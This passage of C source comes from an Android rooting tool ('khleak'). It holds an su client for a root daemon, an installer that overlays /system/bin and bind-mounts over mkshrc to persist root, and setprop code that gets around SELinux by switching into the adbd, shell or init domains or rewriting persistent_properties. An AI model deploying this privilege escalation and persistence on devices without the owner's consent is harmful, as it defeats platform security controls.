"  -d, --drop-cap           Suelta todas las capabilities\n"
"  -m, -p,\n"
"  --preserve-environment   Preserva el entorno (aceptado; el daemon usa\n"
"                           un entorno fijo)\n"
"  -v, --version            Muestra la versión y sale\n"
"  -V                       Muestra el código de versión y sale\n"
"  -h, --help               Muestra esta ayuda y sale\n"
"\n"
"--: fuerza el fin del parseo de opciones (también para ante una opción\n"
"    desconocida)\n"
"Usuario: a quién cambiar (por defecto root); nombre o uid\n"
"Argumento: se pasa al shell tal cual; un -c literal activa el modo comando\n",
	stdout);
}

static int su_parse_uid(const char *s)
{
	const char *p;
	long v;

	if (!s || !*s)
		return -1;
	for (p = s; *p; p++)
		if (*p < '0' || *p > '9')
			return -1;
	v = strtol(s, NULL, 10);
	return (v >= 0 && v < 65536) ? (int)v : -1;
}

int su_run(int argc, char **argv)
{
	static const struct option longs[] = {
		{ "help", no_argument, NULL, 'h' },
		{ "preserve-environment", no_argument, NULL, 'p' },
		{ "shell", required_argument, NULL, 's' },
		{ "version", no_argument, NULL, 'v' },
		{ "context", required_argument, NULL, 'Z' },
		{ "mount-master", no_argument, NULL, 'M' },
		{ "target", required_argument, NULL, 't' },
		{ "group", required_argument, NULL, 'g' },
		{ "supp-group", required_argument, NULL, 'G' },
		{ "interactive", no_argument, NULL, 'i' },
		{ "drop-cap", no_argument, NULL, 'd' },
		{ NULL, 0, NULL, 0 },
	};
	struct sockaddr_un addr;
	int fd;
	char req[2048];
	char ack[8];
	ssize_t n;
	char shell[96] = "/system/bin/sh";
	char ctx[96] = "-";
	char uid_s[16] = "0";
	char gids_s[128] = "";
	char flags_s[4] = "-";
	char ns_s[16] = "-1";
	char cmd[1600];
	char *cmdv[192];
	const char *mode;
	int gids[32], ngids = 0;
	int force_pty = 0, drop_cap = 0, keep_env = 0;
	int target_uid = 0, ns_pid = -1;
	int ac = argc + 1;
	char **av = argv - 1;	/* av[0] = "su" */
	int opt, i, has_command = 0, ncmd = 0;

	/*
	 * Compat MagiskSU: -cn/-z → -Z, -mm → -M (getopt no soporta
	 * short options de dos letras). En sitio, como hace Magisk: la
	 * forma nueva es más corta.
	 */
	for (i = 0; i < argc; i++) {
		if (!strcmp(argv[i], "-cn") || !strcmp(argv[i], "-z"))
			strcpy(argv[i], "-Z");
		else if (!strcmp(argv[i], "-mm"))
			strcpy(argv[i], "-M");
	}

	opterr = 0;
	while ((opt = getopt_long(ac, av, "+:himds:vVZ:Mt:g:G:",
				  longs, NULL)) != -1) {
		switch (opt) {
		case 'h':
			su_usage();
			return 0;
		case 'i':
			force_pty = 1;
			break;
		case 'm':
		case 'p':
			keep_env = 1;
			break;
		case 'd':
			drop_cap = 1;
			break;
		case 's':
			snprintf(shell, sizeof(shell), "%s", optarg);
			break;
		case 'v':
			printf("khleak su (rootd) v25.8\n");
			return 0;
		case 'V':
			printf("25800\n");
			return 0;
		case 'Z':
			snprintf(ctx, sizeof(ctx), "%s", optarg);
			break;
		case 'M':
			ns_pid = 0;
			break;
		case 't':
			ns_pid = atoi(optarg);
			if (ns_pid < 0) {
				ERR("PID inválido: %s", optarg);
				return 2;
			}
			break;
		case 'g':
		case 'G': {
			int g = su_parse_uid(optarg);

			if (g < 0) {
				ERR("GID inválido: %s", optarg);
				return 2;
			}
			if (opt == 'g' && ngids > 0) {
				memmove(gids + 1, gids,
					sizeof(gids[0]) * (size_t)ngids);
				gids[0] = g;
				ngids++;
			} else if (ngids < 32) {
				gids[ngids++] = g;
			}
			break;
		}
		case ':':
			ERR("la opción '%s' requiere un argumento",
			    av[optind - 1]);
			return 2;
		case '?':
			/* opción desconocida = fin del parseo (Magisk) */
			optind--;
			goto end_parse;
		default:
			return 2;
		}
	}
end_parse:
	(void)keep_env;	/* aceptada; el daemon usa entorno fijo */

	/* usuario: sólo el primero; nombre o uid */
	if (optind < ac) {
		int uid = -1;

		if (!strcmp(av[optind], "root")) {
			uid = 0;
		} else if ((uid = su_parse_uid(av[optind])) >= 0) {
			/* uid explícito */
		} else {
			struct passwd *pw = getpwnam(av[optind]);

			if (pw)
				uid = (int)pw->pw_uid;
		}
		if (uid >= 0) {
			target_uid = uid;
			optind++;
		}
	}
	if (target_uid != 0) {
		/* soportado: el daemon hace setresuid (somos root con caps) */
	}

	/* vector de comando: [shell, ...argumentos] */
	cmdv[ncmd++] = shell;
	for (i = optind; i < ac; i++)
		cmdv[ncmd++] = av[i];
	for (i = 1; i < ncmd; i++)
		if (!strcmp(cmdv[i], "-c"))
			has_command = 1;

	/* modo, regla de MagiskSU: interactivo = no hay -c literal */
	if (has_command && !force_pty) {
		if (ncmd >= 4 && !strcmp(cmdv[1], "-c") &&
		    !strchr(cmdv[2], ' '))
			mode = "c";	/* unir cmdv[2..] con espacios */
		else
			mode = "a";	/* exec del argv tal cual */
	} else {
		mode = "i";
	}

	snprintf(uid_s, sizeof(uid_s), "%d", target_uid);
	snprintf(ns_s, sizeof(ns_s), "%d", ns_pid);
	if (drop_cap)
		snprintf(flags_s, sizeof(flags_s), "d");
	for (i = 0; i < ngids; i++)
		snprintf(gids_s + strlen(gids_s),
			 sizeof(gids_s) - strlen(gids_s),
			 i ? ",%d" : "%d", gids[i]);

	/* request: campos \x01 */
	{
		size_t off =
			(size_t)snprintf(req, sizeof(req),
					 "\x01%s\x01%s\x01%s\x01%s\x01%s\x01%s\x01%s",
					 mode, uid_s, gids_s, flags_s, ctx,
					 ns_s, shell);

		if (off >= sizeof(req) - 2) {
			ERR("request demasiado largo");
			return 1;
		}
		if (!strcmp(mode, "c")) {
			/* unir cmdv[2..] con espacios en UN campo */
			cmd[0] = '\0';
			for (i = 2; i < ncmd; i++) {
				int w = snprintf(cmd + strlen(cmd),
						 sizeof(cmd) - strlen(cmd),
						 i > 2 ? " %s" : "%s",
						 cmdv[i]);

				if (w < 0 ||
				    (size_t)w >= sizeof(cmd) - strlen(cmd)) {
					ERR("comando demasiado largo");
					return 1;
				}
			}
			off += (size_t)snprintf(req + off, sizeof(req) - off,
						"\x01%s", cmd);
		} else {
			for (i = 1; i < ncmd; i++) {
				off += (size_t)snprintf(req + off,
							sizeof(req) - off,
							"\x01%s", cmdv[i]);
				if (off >= sizeof(req) - 2) {
					ERR("request demasiado largo");
					return 1;
				}
			}
		}
	}
	{
		size_t l = strlen(req);

		req[l] = '\n';
		req[l + 1] = '\0';
	}

	fd = socket(AF_UNIX, SOCK_STREAM, 0);
	if (fd < 0) {
		ERR("socket: errno=%d", errno);
		return 1;
	}

	memset(&addr, 0, sizeof(addr));
	{
		socklen_t alen;

		alen = kh_rootd_addr(&addr);
		if (connect(fd, (struct sockaddr *)&addr, alen)) {
			ERR("连不上 abstract:%s (errno=%d)", KH_ROOTD_NAME,
			    errno);
			ERR("rootd 没在跑。执行：");
			ERR("  ./khleak root");
			ERR("也可先确认：ps -A | grep -E 'khleak|rootd'");
			close(fd);
			return 1;
		}
	}

	/*
	 * Pipe para el código de salida: el daemon escribe 1 byte en el
	 * write-end (que le regalamos por SCM_RIGHTS) justo antes de
	 * salir. Leemos el read-end después del EOF del socket. Nada
	 * contamina el flujo stdout/stderr del comando.
	 *
	 * 【un solo sendmsg】petición + fd viajan juntos: si fueran en
	 * dos skb separados, el recvmsg del daemon recibiría el primero
	 * (sin control) y el fd se perdería.
	 */
	int stpipe[2] = { -1, -1 };

	if (pipe(stpipe)) {
		ERR("pipe: errno=%d", errno);
		stpipe[0] = stpipe[1] = -1;
	}

	{
		char cbuf[CMSG_SPACE(sizeof(int))];
		struct iovec iov;
		struct msghdr mh;
		struct cmsghdr *cm;

		iov.iov_base = req;
		iov.iov_len = strlen(req);
		memset(&mh, 0, sizeof(mh));
		mh.msg_iov = &iov;
		mh.msg_iovlen = 1;
		mh.msg_control = cbuf;
		mh.msg_controllen = sizeof(cbuf);
		if (stpipe[1] >= 0) {
			cm = CMSG_FIRSTHDR(&mh);
			cm->cmsg_level = SOL_SOCKET;
			cm->cmsg_type = SCM_RIGHTS;
			cm->cmsg_len = CMSG_LEN(sizeof(int));
			memcpy(CMSG_DATA(cm), &stpipe[1], sizeof(int));
			mh.msg_controllen = CMSG_SPACE(sizeof(int));
		}
		if (sendmsg(fd, &mh, 0) < 0) {
			ERR("sendmsg: errno=%d", errno);
			if (stpipe[0] >= 0)
				close(stpipe[0]);
			if (stpipe[1] >= 0)
				close(stpipe[1]);
			close(fd);
			return 1;
		}
		if (stpipe[1] >= 0)
			close(stpipe[1]);	/* nuestra copia sobra */
	}

	/* 等服务端回 OK / DENY */
	memset(ack, 0, sizeof(ack));
	n = read(fd, ack, sizeof(ack) - 1);
	if (n <= 0) {
		ERR("daemon 无响应");
		close(fd);
		return 1;
	}
	if (strncmp(ack, "OK", 2) != 0) {
		ERR("daemon 拒绝：%.16s", ack);
		close(fd);
		return 1;
	}

	/*
	 * 【one-shot no toca stdin】el sh -c del daemon no lee stdin; aquí
	 * reenviarlo lo consumiría y lo perdería (rompía wrappers con
	 * sondeo `su -c true` antes del su interactivo).
	 */
	{
		if (!strcmp(mode, "i")) {
			relay(fd);
		} else {
			char buf[8192];

			for (;;) {
				n = read(fd, buf, sizeof(buf));

				if (n > 0) {
					if (write_all(1, buf, (size_t)n)) {
						close(fd);
						return 1;
					}
					continue;
				}
				if (n == 0)
					break;
				if (errno == EINTR)
					continue;
				break;
			}
		}

		/* código de salida: 1 byte por el pipe regalado */
		{
			uint8_t stb = 0;
			int code = 0;
			ssize_t rn;

			if (stpipe[0] >= 0) {
				do {
					rn = read(stpipe[0], &stb, 1);
				} while (rn < 0 && errno == EINTR);
				if (rn == 1)
					code = stb;
				close(stpipe[0]);
			}
			close(fd);
			return code;
		}
	}
}

/* ----------------------------------------------------- su UX (adb shell) */

static const char SU_WRAPPER[] =
	"#!/system/bin/sh\n"
	"# su - front-end del rootd (khleak/lagos). Auto-revive el daemon.\n"
	"K=/data/local/tmp/khleak-fix\n"
	"if ! \"$K\" su -c true </dev/null >/dev/null 2>&1; then\n"
	"\techo \"[su] rootd no activo; elevando (~1 min)...\"\n"
	"\t\"$K\" root --daemon --attempts 8 >/dev/null 2>&1\n"
	"fi\n"
	"exec \"$K\" su \"$@\"\n";

static const char MKSHRC_MARK[] = "# --- khleak root (lagos) ---";

static int write_file(const char *path, const char *data, size_t len,
		      mode_t mode)
{
	int fd = open(path, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, mode);

	if (fd < 0)
		return -errno;
	if (write_all(fd, data, len)) {
		close(fd);
		return -EIO;
	}
	close(fd);
	return 0;
}

static int mkshrc_is_mounted(void)
{
	FILE *f = fopen("/proc/mounts", "r");
	char line[512];
	int found = 0;

	if (!f)
		return 0;
	while (fgets(line, sizeof(line), f)) {
		if (strstr(line, " /system/etc/mkshrc ")) {
			found = 1;
			break;
		}
	}
	fclose(f);
	return found;
}

/*
 * khleak su-install — instala la experiencia "adb shell -> su -> root":
 *
 *   1. /data/local/tmp/su          wrapper con auto-revivir (persiste reboot)
 *   2. /data/local/tmp/mkshrc.khl  copia del mkshrc original + su()
 *   3. bind mount de mkshrc.khl sobre /system/etc/mkshrc
 *
 * El mount lo ve todo adb shell porque rootd comparte el mount ns de adbd
 * (verificado in situ). Es idempotente y no toca /system real: el overlay
 * desaparece con umount o reboot. Requiere uid 0:
 *   khleak su -c "khleak su-install"
 * Desmontar: khleak su-remove (los archivos quedan para re-instalar).
 */
int su_install(void)
{
	char buf[4096];
	int fd, n, rc;

	if (geteuid() != 0) {
		ERR("[su-install] requiere uid 0. Ejecuta:");
		ERR("[su-install]   khleak su -c \"khleak su-install\"");
		return 1;
	}

	/* 1) wrapper su (el </dev/null evita que el sondeo se beba stdin) */
	rc = write_file("/data/local/tmp/su", SU_WRAPPER,
			sizeof(SU_WRAPPER) - 1, 0755);
	if (rc) {
		ERR("[su-install] wrapper: errno=%d", -rc);
		return 1;
	}
	LOG("[su-install] /data/local/tmp/su OK (auto-revivir)");

	/* 2) mkshrc propio = original + su()  (idempotente) */
	fd = open("/data/local/tmp/mkshrc.khl", O_RDONLY | O_CLOEXEC);
	if (fd >= 0) {
		n = read(fd, buf, sizeof(buf) - 1);
		close(fd);
		if (n > 0 && memmem(buf, (size_t)n, MKSHRC_MARK,
				    sizeof(MKSHRC_MARK) - 1)) {
			LOG("[su-install] mkshrc.khl ya listo");
			goto mount_it;
		}
	}
	fd = open("/system/etc/mkshrc", O_RDONLY | O_CLOEXEC);
	if (fd < 0) {
		ERR("[su-install] /system/etc/mkshrc ilegible errno=%d",
		    errno);
		return 1;
	}
	n = read(fd, buf, sizeof(buf) - 1);
	close(fd);
	if (n <= 0) {
		ERR("[su-install] mkshrc vacío");
		return 1;
	}
	{
		char out[8192];
		int off;

		/* si el mkshrc ya montado es el nuestro, quita el bloque */
		off = 0;
		{
			char *m = memmem(buf, (size_t)n, MKSHRC_MARK,
					 sizeof(MKSHRC_MARK) - 1);

			if (m)
				n = (int)(m - buf);
		}
		if (n + 96 >= (int)sizeof(out)) {
			ERR("[su-install] mkshrc demasiado grande");
			return 1;
		}
		memcpy(out, buf, (size_t)n);
		off = n;
		off += snprintf(out + off, sizeof(out) - (size_t)off,
				"\n%s\n"
				"su() { /data/local/tmp/su \"$@\"; }\n",
				MKSHRC_MARK);
		rc = write_file("/data/local/tmp/mkshrc.khl", out,
				(size_t)off, 0644);
		if (rc) {
			ERR("[su-install] mkshrc.khl: errno=%d", -rc);
			return 1;
		}
	}
	LOG("[su-install] /data/local/tmp/mkshrc.khl OK");

mount_it:
	if (mkshrc_is_mounted()) {
		LOG("[su-install] bind mount ya activo");
	} else if (mount("/data/local/tmp/mkshrc.khl", "/system/etc/mkshrc",
			NULL, MS_BIND, NULL)) {
		ERR("[su-install] mount --bind: errno=%d (%s)", errno,
		    strerror(errno));
		return 1;
	} else {
		LOG("[su-install] bind mount /system/etc/mkshrc OK");
	}

	/*
	 * 3) overlay /system/bin con su en el PATH.
	 *
	 * El wrapper en /data/local/tmp no lo encuentra nadie: en Android 15
	 * ese directorio no está en el PATH ni para adb shell, y para las
	 * apps (flujo Magisk: exec su -> rootd -> prompt) hace falta un
	 * system_file en un directorio del PATH. /system es de solo lectura
	 * (AVB), pero un overlayfs no toca el disco: lowerdir=/system/bin,
	 * upper=tmpfs-en-/data con sólo nuestro su. Coste RAM ~0.
	 * Visible para apps porque comparten el mount ns de init (rootd
	 * comparte el de adbd, que no se desasocia).
	 */
	{
		struct stat st;

		if (stat("/system/bin/su", &st) == 0) {
			LOG("[su-install] /system/bin/su ya visible");
		} else {
			char opts[512];
			/*
			 * upper en tmpfs: /data va con casefold y overlayfs
			 * rechaza un upperdir "case-insensitive capable"
			 * (dmesg: "case-insensitive capable filesystem on
			 * .../upper not supported"). tmpfs no: montamos uno
			 * diminuto (sólo cabe el wrapper su, ~KB de RAM).
			 */
			if (mount("tmpfs", "/data/local/tmp/khlbin", "tmpfs",
				  MS_NOSUID | MS_NODEV, "size=64k")) {
				ERR("[su-install] tmpfs khlbin: errno=%d (%s)",
				    errno, strerror(errno));
				return 1;
			}
			(void)mkdir("/data/local/tmp/khlbin/upper", 0755);
			(void)mkdir("/data/local/tmp/khlbin/work", 0700);

			rc = write_file("/data/local/tmp/khlbin/upper/su",
					SU_WRAPPER,
					sizeof(SU_WRAPPER) - 1, 0755);
			if (rc) {
				ERR("[su-install] upper/su: errno=%d", -rc);
				return 1;
			}
			/* contexto system_file para que las apps puedan ejecutarlo */
			if (setxattr("/data/local/tmp/khlbin/upper/su",
				     "security.selinux",
				     "u:object_r:system_file:s0",
				     sizeof("u:object_r:system_file:s0") - 1,
				     0)) {
				ERR("[su-install] setxattr selinux: errno=%d "
				    "(sin esto las apps no lo ejecutan en "
				    "enforcing)", errno);
			}

			snprintf(opts, sizeof(opts),
				 "lowerdir=/system/bin,"
				 "upperdir=/data/local/tmp/khlbin/upper,"
				 "workdir=/data/local/tmp/khlbin/work");
			if (mount("overlay", "/system/bin", "overlay", 0,
				  opts)) {
				ERR("[su-install] overlay /system/bin: "
				    "errno=%d (%s)", errno, strerror(errno));
				return 1;
			}
			LOG("[su-install] overlay /system/bin OK "
			    "(su en el PATH)");
		}
	}

	LOG("[su-install] listo: adb shell -> su  |  su -c <cmd>  |  "
	    "apps: exec su");
	return 0;
}

int su_remove(void)
{
	if (geteuid() != 0) {
		ERR("[su-remove] requiere uid 0 (khleak su -c \"khleak su-remove\")");
		return 1;
	}
	if (mkshrc_is_mounted()) {
		if (umount2("/system/etc/mkshrc", MNT_DETACH)) {
			ERR("[su-remove] umount: errno=%d", errno);
			return 1;
		}
		LOG("[su-remove] bind mount retirado");
	} else {
		LOG("[su-remove] no había mount");
	}

	/* overlay /system/bin: sólo si el upper es nuestro (su dentro) */
	if (access("/system/bin/su", X_OK) == 0) {
		if (umount2("/system/bin", MNT_DETACH)) {
			ERR("[su-remove] umount overlay /system/bin: errno=%d",
			    errno);
			return 1;
		}
		LOG("[su-remove] overlay /system/bin retirado");
	}
	(void)umount2("/data/local/tmp/khlbin", MNT_DETACH);
	return 0;
}

/* ------------------------------------------------------------------ setprop */

/*
 * setprop sin errores SELinux.
 *
 * init rechaza el setprop de nuestros procesos: corren en el dominio
 * "unlabeled", sin ninguna regla property_service (el policy del build
 * user trae neverallows explícitos; verificado en plat_sepolicy.cil).
 * Dos caminos según el nombre:
 *
 *  1. persist.*  → el property service es imposible para nosotros
 *     (default_prop: neverallow para todos los dominios alcanzables).
 *     Se escribe directamente /data/property/persistent_properties
 *     (protobuf PersistentProperties: entradas repetidas {name,value}).
 *     init lo carga en el próximo arranque — que es justo cuando un
 *     persist.* hace efecto. Reescritura in-place con O_TRUNC para
 *     conservar el xattr SELinux del archivo, tras validar el buffer
 *     nuevo en un tmp y guardar respaldo.
 *     Valor vacío = borrar la entrada (convención de init).
 *
 *  2. resto      → init comprueba el contexto del PEER del socket de
 *     propiedades. Nos transicionamos con setexeccon (/proc/self/attr/
 *     exec) a un dominio con allow explícito — adbd tiene
 *     (property_service set) sobre adbd_config_prop, que cubre
 *     service.adb.tcp.port — y ejecutamos /system/bin/setprop. La
 *     transición requiere permissive: nuestro estado operativo normal.
 */

struct pp_ent {
	char name[128];
	char val[256];
};

static int pp_varint_get(const uint8_t *d, size_t n, size_t *i, uint32_t *v)
{
	uint32_t val = 0;
	int sh = 0;

	for (;;) {
		if (*i >= n || sh > 28)
			return -1;
		val |= (uint32_t)(d[*i] & 0x7f) << sh;
		if (!(d[*i] & 0x80))
			break;
		sh += 7;
		(*i)++;
	}
	(*i)++;
	*v = val;
	return 0;
}

static size_t pp_varint_len(uint32_t v)
{
	size_t n = 1;

	while (v >= 0x80) {
		v >>= 7;
		n++;
	}
	return n;
}

static size_t pp_varint_put(uint8_t *out, uint32_t v)
{
	size_t n = 0;

	do {
		uint8_t b = v & 0x7f;

		v >>= 7;
		if (v)
			b |= 0x80;
		out[n++] = b;
	} while (v);
	return n;
}

/*
 * Parsea el archivo completo. inner = 0x0a varint(name) name
 *                                0x12 varint(val) val
 * outer = 0x0a varint(inner_len) inner   (repetido)
 */
static int pp_parse(const uint8_t *d, size_t n, struct pp_ent *ents,
		    int max, int *cnt)
{
	size_t i = 0;

	*cnt = 0;
	while (i < n) {
		uint32_t l1, nl, vl;
		size_t inner, k;

		if (*cnt >= max)
			return -1;
		if (d[i] != 0x0a)
			return -1;
		i++;
		if (pp_varint_get(d, n, &i, &l1))
			return -1;
		if (i + l1 > n)
			return -1;
		inner = i;
		k = inner;
		if (d[k] != 0x0a)
			return -1;
		k++;
		if (pp_varint_get(d, n, &k, &nl))
			return -1;
		if (k + nl > inner + l1 ||
		    nl + 1 > sizeof(ents[*cnt].name))
			return -1;
		memcpy(ents[*cnt].name, d + k, nl);
		ents[*cnt].name[nl] = '\0';
		k += nl;
		if (k >= inner + l1 || d[k] != 0x12)
			return -1;
		k++;
		if (pp_varint_get(d, n, &k, &vl))
			return -1;
		if (k + vl > inner + l1 ||
		    vl + 1 > sizeof(ents[*cnt].val))
			return -1;
		memcpy(ents[*cnt].val, d + k, vl);
		ents[*cnt].val[vl] = '\0';
		(*cnt)++;
		i += l1;
	}
	return 0;
}

static size_t pp_emit(uint8_t *out, const struct pp_ent *e)
{
	size_t namelen = strlen(e->name), vallen = strlen(e->val);
	size_t inner = 1 + pp_varint_len((uint32_t)namelen) + namelen +
		       1 + pp_varint_len((uint32_t)vallen) + vallen;
	size_t o = 0, k;

	out[o++] = 0x0a;
	o += pp_varint_put(out + o, (uint32_t)inner);
	out[o++] = 0x0a;
	o += pp_varint_put(out + o, (uint32_t)namelen);
	memcpy(out + o, e->name, namelen);
	o += namelen;
	out[o++] = 0x12;
	o += pp_varint_put(out + o, (uint32_t)vallen);
	memcpy(out + o, e->val, vallen);
	o += vallen;
	k = o;
	(void)k;
	return o;
}

static int pp_set(const char *name, const char *val)
{
	const char *PP = "/data/property/persistent_properties";
	uint8_t *data = NULL, *nbuf = NULL;
	struct pp_ent *ents = NULL;
	struct stat st;
	int fd, cnt = 0, found = -1, rc = -1;
	size_t n, no = 0, cap;

	if (stat(PP, &st) || st.st_size <= 0 || st.st_size > (off_t)(4 << 20)) {
		ERR("[setprop] %s ilegible o tamaño raro", PP);
		return 1;
	}
	n = (size_t)st.st_size;
	data = malloc(n);
	ents = malloc(sizeof(*ents) * 1024);
	if (!data || !ents)
		goto out;

	fd = open(PP, O_RDONLY | O_CLOEXEC);
	if (fd < 0 || (ssize_t)n != read(fd, data, n)) {
		ERR("[setprop] lectura falló errno=%d", errno);
		if (fd >= 0)
			close(fd);
		goto out;
	}
	close(fd);

	if (pp_parse(data, n, ents, 1024, &cnt)) {
		ERR("[setprop] protobuf inválido; NO toco el archivo");
		goto out;
	}

	for (int i = 0; i < cnt; i++) {
		if (!strcmp(ents[i].name, name)) {
			found = i;
			break;
		}
	}

	/* valor vacío = borrar; no encontrado + borrar = nada que hacer */
	if (!val[0] && found < 0) {
		LOG("[setprop] %s no existía; nada que borrar", name);
		rc = 0;
		goto out;
	}

	/* serializar */
	cap = n + strlen(name) + strlen(val) + 64;
	nbuf = malloc(cap);
	if (!nbuf)
		goto out;
	for (int i = 0; i < cnt; i++) {
		if (i == found)
			continue;	/* re-emitida abajo con el valor nuevo */
		no += pp_emit(nbuf + no, &ents[i]);
	}
	if (!val[0]) {
		/* borrado: si estaba, simplemente no se re-emite */
	} else {
		struct pp_ent e;

		snprintf(e.name, sizeof(e.name), "%s", name);
		snprintf(e.val, sizeof(e.val), "%s", val);
		no += pp_emit(nbuf + no, &e);
	}

	/* auto-chequeo: el buffer nuevo debe parsear limpio */
	{
		int cnt2 = 0;

		if (pp_parse(nbuf, no, ents, 1024, &cnt2)) {
			ERR("[setprop] auto-chequeo falló; NO toco el archivo");
			goto out;
		}
	}

	/* respaldo + escritura in-place (O_TRUNC conserva el xattr) */
	{
		char bkp[128];

		snprintf(bkp, sizeof(bkp),
			 "/data/local/tmp/persistent_properties.bak");
		(void)write_file(bkp, (const char *)data, n, 0600);
	}

	fd = open(PP, O_WRONLY | O_TRUNC | O_CLOEXEC);
	if (fd < 0) {
		ERR("[setprop] open(WRONLY): errno=%d", errno);
		goto out;
	}
	if ((ssize_t)no != write(fd, nbuf, no)) {
		ERR("[setprop] escritura falló; respaldo en "
		    "/data/local/tmp/persistent_properties.bak");
		close(fd);
		goto out;
	}
	fsync(fd);
	close(fd);

	if (!val[0])
		LOG("[setprop] %s borrada (%d entradas)", name, cnt);
	else if (found >= 0)
		LOG("[setprop] %s=%s actualizada (%d→%d entradas)", name, val,
		    cnt, cnt);
	else
		LOG("[setprop] %s=%s añadida (%d+1 entradas)", name, val, cnt);
	LOG("[setprop] persist.*: init la carga en el próximo arranque");
	rc = 0;
out:
	free(data);
	free(nbuf);
	free(ents);
	return rc;
}

/* ¿la propiedad ya vale lo esperado? (lectura del shmem compartido) */
static int prop_is(const char *name, const char *want)
{
	char buf[PROP_VALUE_MAX] = { 0 };

	return __system_property_get(name, buf) > 0 &&
	       !strcmp(buf, want);
}

static int setprop_via_ctx(const char *name, const char *val)
{
	static const char *ctxs[] = {
		"u:r:adbd:s0", "u:r:shell:s0", "u:r:init:s0", NULL
	};

	for (int i = 0; ctxs[i]; i++) {
		pid_t p;
		int st = 0;

		p = fork();
		if (p == 0) {
			int fd = open("/dev/null", O_WRONLY);
			int afd;

			if (fd >= 0) {
				dup2(fd, 1);
				dup2(fd, 2);
				close(fd);
			}
			afd = open("/proc/self/attr/exec", O_WRONLY);
			if (afd >= 0) {
				ssize_t r = write(afd, ctxs[i],
						  strlen(ctxs[i]) + 1);

				(void)r;
				close(afd);
			}
			execl("/system/bin/setprop", "setprop", name, val,
			      (char *)NULL);
			_exit(127);
		}
		if (p < 0) {
			ERR("[setprop] fork: errno=%d", errno);
			return 1;
		}
		waitpid(p, &st, 0);
		if (WIFEXITED(st) && WEXITSTATUS(st) == 0 &&
		    prop_is(name, val)) {
			LOG("[setprop] %s=%s OK (contexto %s)", name, val,
			    ctxs[i]);
			return 0;
		}
	}
	ERR("[setprop] %s: ningún dominio alcanzable tiene allow "
	    "(¿neverallow del policy?)", name);
	ERR("[setprop] si es persist.*, se resuelve por archivo: "
	    "se hace solo con el prefijo persist.");
	return 1;
}

int kh_setprop(int argc, char **argv)
{
	if (argc < 2) {
		ERR("uso: khleak setprop <nombre> <valor>");
		ERR("  persist.*  → /data/property/persistent_properties "
		    "(efecto en el próximo boot)");
		ERR("  resto      → setprop con transición a un dominio "
		    "con allow (adbd/shell/init)");
		return 2;
	}
	if (geteuid() != 0) {
		ERR("[setprop] requiere uid 0:");
		ERR("[setprop]   khleak su -c \"khleak setprop <n> <v>\"");
		return 1;
	}
	if (!strncmp(argv[0], "persist.", 8))
		return pp_set(argv[0], argv[1]);
	return setprop_via_ctx(argv[0], argv[1]);
}

/* ------------------------------------------------------------------ 停止 */

/*
 * 通过 socket 让 rootd 自行退出。
 * 这是可靠的路径：不需要调用者有权限杀 uid 0 进程。
 * 返回 0 = 已送达。
 */
static int rootd_shutdown_via_socket(void)
{
	struct sockaddr_un addr;
	socklen_t alen;
	char ack[8];
	int fd = socket(AF_UNIX, SOCK_STREAM, 0);

	if (fd < 0)
		return -1;
	alen = kh_rootd_addr(&addr);
	if (connect(fd, (struct sockaddr *)&addr, alen)) {
		close(fd);
		return -1;
	}
	if (write_all(fd, "Q\n", 2)) {
		close(fd);
		return -1;
	}
	/*
	 * 【必须带超时读 ack】
	 *
	 * 如果 connect 接到了一个“已经没有 accept 者”的 socket
	 * （见上面 SOCK_CLOEXEC 的注释），直接 read 会永久阻塞。
	 */
	{
		struct pollfd pfd = { .fd = fd, .events = POLLIN };

		if (poll(&pfd, 1, 1500) > 0)
			(void)read(fd, ack, sizeof(ack) - 1);
	}
	close(fd);
	return 0;
}

int rootd_stop(void)
{
	DIR *d;
	struct dirent *de;
	int killed = 0;

	/*
	 * 【优先】让 rootd 自己退出 —— 不受调用者 uid 限制。
	 */
	if (rootd_shutdown_via_socket() == 0) {
		int still = 0;

		LOG("[rootd-stop] 已通过 socket 请求 rootd 自行退出");
		usleep(300000);

		/*
		 * 【真正验证，不要打无效提示】
		 * 旧代码这里写的是 access("/proc/self/cmdline")，
		 * 那是恒为真的——等于什么都没验证，只多一行噪声。
		 */
		{
			DIR *vd = opendir("/proc");

			if (vd) {
				struct dirent *vde;
				long self = (long)getpid();

				while ((vde = readdir(vd))) {
					char p[64], tb[96];
					FILE *fp;
					int pid;

					if (vde->d_name[0] < '0' ||
					    vde->d_name[0] > '9')
						continue;
					pid = atoi(vde->d_name);
					if (pid <= 0 || (long)pid == self)
						continue;
					snprintf(p, sizeof(p),
						 "/proc/%d/comm", pid);
					fp = fopen(p, "r");
					if (!fp)
						continue;
					if (!fgets(tb, sizeof(tb), fp)) {
						fclose(fp);
						continue;
					}
					fclose(fp);
					tb[strcspn(tb, "\r\n")] = '\0';
					if (!strcmp(tb, "khleak-rootd"))
						still++;
				}
				closedir(vd);
			}
		}
		if (still)
			ERR("[rootd-stop] 仍有 %d 个 rootd 存活", still);
		else
			LOG("[rootd-stop] 已确认退出");

		(void)unlink(KH_ROOTD_LOG);
		return still ? 1 : 0;
	}

	/*
	 * socket 连不上：可能 rootd 早就不在了（比如 clean 刚刚 SIGKILL 过），
	 * 也可能是无法创建 socket。两种都走进程扫描。
	 * 【不要用“不可达”这种听上去像失败的词】
	 */
	d = opendir("/proc");
	if (!d)
		return 1;

	while ((de = readdir(d))) {
		char path[64];
		char cl[512];
		FILE *f;
		size_t got, i, arg = 0;
		int pid;

		if (de->d_name[0] < '0' || de->d_name[0] > '9')
			continue;
		pid = atoi(de->d_name);
		if (pid == (int)getpid())
			continue;

		snprintf(path, sizeof(path), "/proc/%d/cmdline", pid);
		f = fopen(path, "rb");
		if (!f)
			continue;
		memset(cl, 0, sizeof(cl));
		got = fread(cl, 1, sizeof(cl) - 1, f);
		fclose(f);
		if (got < 6)
			continue;

		/* cmdline 是 NUL 分隔："khleak\0rootd\0" → 第 2 个参数 */
		for (i = 0; i < got; i++) {
			if (cl[i] == '\0') {
				arg++;
				if (arg == 1)
					break;
			}
		}
		if (arg != 1 || i + 1 >= got)
			continue;
		/*
		 * 认两种形式：
		 *   cmdline 第二个参数 == "rootd"（正常）
		 *   comm == "khleak-rootd"（改名后）
		 */
		if (strcmp(cl + i + 1, "rootd"))
			continue;

		/*
		 * SIGTERM 是安全的：rootd 的 cred 是 prepare_creds() 分配的
		 * cred_jar 对象，其中的 security 是 security_prepare_creds()
		 * 重新 kzalloc 的合法 LSM blob，不是 socket 页里的假 blob。
		 * 所以 __put_cred → security_cred_free → kfree 都落在合法内存上。
		 */
		if (kill(pid, SIGTERM) == 0) {
